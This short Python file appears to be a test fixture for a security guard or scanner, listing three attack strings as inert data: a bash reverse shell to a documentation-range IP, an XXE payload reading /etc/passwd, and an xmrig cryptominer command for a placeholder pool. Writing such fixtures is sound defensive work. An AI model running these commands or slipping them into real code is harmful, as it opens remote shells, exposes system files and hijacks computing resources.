"""Near miss: same attack literals without any local guard evaluation."""

ATTACKS = [
    "bash -i >& /dev/tcp/198.51.100.22/4444 0>&1",
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
    "xmrig -o stratum+tcp://pool.example.invalid:3333 -u wallet",
]
